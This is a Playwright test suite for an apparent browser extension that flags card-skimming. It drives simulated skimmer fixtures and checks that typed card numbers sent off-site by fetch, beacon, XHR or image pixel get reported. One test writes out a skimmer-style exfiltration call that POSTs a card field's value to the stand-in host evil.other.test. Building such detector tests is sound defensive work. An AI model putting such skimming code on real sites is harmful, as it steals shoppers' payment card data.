import {
  chromium,
  expect,
  test,
  type BrowserContext,
  type Page,
} from "@playwright/test";
import { resolve } from "node:path";
import { makeLuhnNumber } from "../helpers";

interface OutgoingHint {
  destinationOrigin: string;
  channel: "fetch" | "xhr" | "beacon" | "websocket" | "image";
  typedMatch: boolean;
  cardLike: boolean;
  scriptAssignedMatch: boolean;
  lastActivity: "blur" | "submit" | "pagehide" | null;
  elapsedMs: number | null;
}

interface ScoreUpdate {
  score: number;
  level: "ok" | "warn" | "danger";
  reasons: string[];
}

declare global {
  interface Window {
    __cardGuardReports: OutgoingHint[];
    __cardGuardScores: ScoreUpdate[];
  }
}

let context: BrowserContext;

test.beforeAll(async () => {
  const extensionPath = resolve(process.cwd(), "dist/chrome");
  context = await chromium.launchPersistentContext("", {
    channel: "chromium",
    headless: true,
    args: [
      `--disable-extensions-except=${extensionPath}`,
      `--load-extension=${extensionPath}`,
      "--host-resolver-rules=MAP * 127.0.0.1",
    ],
  });
  await context.route("http://evil.other.test/**", (route) =>
    route.fulfill({ status: 204 }),
  );
  await context.route("https://js.stripe.com/**", (route) =>
    route.fulfill({
      status: 200,
      contentType: "text/html",
      body: `<!doctype html>
        <form><label for="card">Card number</label>
          <input id="card" autocomplete="cc-number" />
          <button type="button">Continue</button>
        </form>
        <script>
          const field = document.querySelector("#card");
          field.addEventListener("blur", () => {
            void fetch("https://js.stripe.com/collect", {
              method: "POST",
              mode: "no-cors",
              body: field.value
            });
          });
        </script>`,
    }),
  );
  await context.addInitScript(() => {
    window.__cardGuardReports = [];
    window.__cardGuardScores = [];
    document.addEventListener("cardguard:outgoing-hint", (event) => {
      window.__cardGuardReports.push(
        (event as CustomEvent<OutgoingHint>).detail,
      );
    });
    document.addEventListener("cardguard:score-update", (event) => {
      window.__cardGuardScores.push((event as CustomEvent<ScoreUpdate>).detail);
    });
  });
});

test.afterAll(async () => {
  await context.close();
});

async function openFixture(page: Page, fixture: string): Promise<void> {
  await page.goto(
    `http://shop.example.test:4173/fixtures/skimmer-sim/${fixture}.html`,
  );
}

async function latestReport(page: Page): Promise<OutgoingHint | undefined> {
  return page.evaluate(() => window.__cardGuardReports.at(-1));
}

async function expectTypedEgress(
  page: Page,
  channel: OutgoingHint["channel"],
  activity: OutgoingHint["lastActivity"],
  cardNumber: string,
): Promise<void> {
  await expect
    .poll(async () => (await latestReport(page))?.channel)
    .toBe(channel);
  const report = await latestReport(page);
  expect(report).toMatchObject({
    destinationOrigin: "http://evil.other.test",
    channel,
    typedMatch: true,
    cardLike: true,
    lastActivity: activity,
  });
  expect(report?.elapsedMs).toEqual(expect.any(Number));
  expect(report?.elapsedMs).toBeGreaterThanOrEqual(0);
  expect(JSON.stringify(report)).not.toContain(cardNumber);
  await expect
    .poll(async () =>
      page.evaluate(() =>
        window.__cardGuardScores.some((update) =>
          update.reasons.includes("typed-card-egress"),
        ),
      ),
    )
    .toBe(true);
}

test("reports typed card matches sent by fetch", async () => {
  const page = await context.newPage();
  await openFixture(page, "fetch");
  const cardNumber = makeLuhnNumber("4", 16);
  await page.locator("#card").fill(cardNumber);
  await page.getByRole("button", { name: "Continue" }).click();

  await expectTypedEgress(page, "fetch", "blur", cardNumber);
  await page.close();
});

test("reports typed card matches sent by sendBeacon", async () => {
  const page = await context.newPage();
  await openFixture(page, "beacon");
  const cardNumber = makeLuhnNumber("4", 16);
  await page.locator("#card").fill(cardNumber);
  await page.getByRole("button", { name: "Continue" }).click();

  await expectTypedEgress(page, "beacon", "submit", cardNumber);
  await page.close();
});

test("reports typed card matches sent by XHR", async () => {
  const page = await context.newPage();
  await openFixture(page, "xhr");
  const cardNumber = makeLuhnNumber("4", 16);
  await page.locator("#card").fill(cardNumber);
  await page.getByRole("button", { name: "Continue" }).click();

  await expectTypedEgress(page, "xhr", "blur", cardNumber);
  await page.close();
});

test("skips oversized binary uploads instead of inspecting them", async () => {
  const page = await context.newPage();
  await openFixture(page, "large-upload");
  await page.getByRole("button", { name: "Upload" }).click();
  await page.waitForTimeout(1_000);

  expect(await page.evaluate(() => window.__cardGuardReports)).toEqual([]);
  expect(
    await page.evaluate(() =>
      window.__cardGuardScores.some((update) =>
        update.reasons.includes("cross-origin-card-payload"),
      ),
    ),
  ).toBe(false);
  await page.close();
});

test("reports typed card matches sent by a new Image pixel", async () => {
  const page = await context.newPage();
  await openFixture(page, "image");
  const cardNumber = makeLuhnNumber("4", 16);
  await page.locator("#card").fill(cardNumber);
  await page.getByRole("button", { name: "Continue" }).click();

  await expectTypedEgress(page, "image", "blur", cardNumber);
  await page.close();
});

test("detects card-like values assigned to unrelated inputs", async () => {
  const page = await context.newPage();
  await openFixture(page, "script-assignment");
  const cardNumber = makeLuhnNumber("4", 16);

  await page.evaluate(async (digits) => {
    const field = document.querySelector<HTMLInputElement>("#unrelated");
    if (!field) {
      throw new Error("fixture input missing");
    }
    field.value = digits;
    await fetch("http://evil.other.test/collect", {
      method: "POST",
      mode: "no-cors",
      body: field.value,
    });
  }, cardNumber);

  await expect
    .poll(async () => (await latestReport(page))?.channel)
    .toBe("fetch");
  const report = await latestReport(page);
  expect(report).toMatchObject({
    typedMatch: false,
    cardLike: true,
    scriptAssignedMatch: true,
  });
  expect(JSON.stringify(report)).not.toContain(cardNumber);
  await page.close();
});

test("allows a legitimate processor-origin post without a page warning", async () => {
  const page = await context.newPage();
  await openFixture(page, "legit-processor");
  await expect
    .poll(() =>
      page
        .frames()
        .some((frame) => frame.url().startsWith("https://js.stripe.com/")),
    )
    .toBe(true);
  const processorFrame = page
    .frames()
    .find((frame) => frame.url().startsWith("https://js.stripe.com/"));
  if (!processorFrame) {
    throw new Error("Processor iframe did not load");
  }

  const cardNumber = makeLuhnNumber("4", 16);
  await processorFrame.locator("#card").fill(cardNumber);
  await processorFrame.getByRole("button", { name: "Continue" }).click();

  await expect
    .poll(() =>
      processorFrame.evaluate(
        () => window.__cardGuardReports.at(-1)?.destinationOrigin,
      ),
    )
    .toBe("https://js.stripe.com");
  const updates = await page.evaluate(() => window.__cardGuardScores);
  expect(updates.every((update) => update.level === "ok")).toBe(true);
  expect(
    updates.some((update) => update.reasons.includes("typed-card-egress")),
  ).toBe(false);
  await page.close();
});
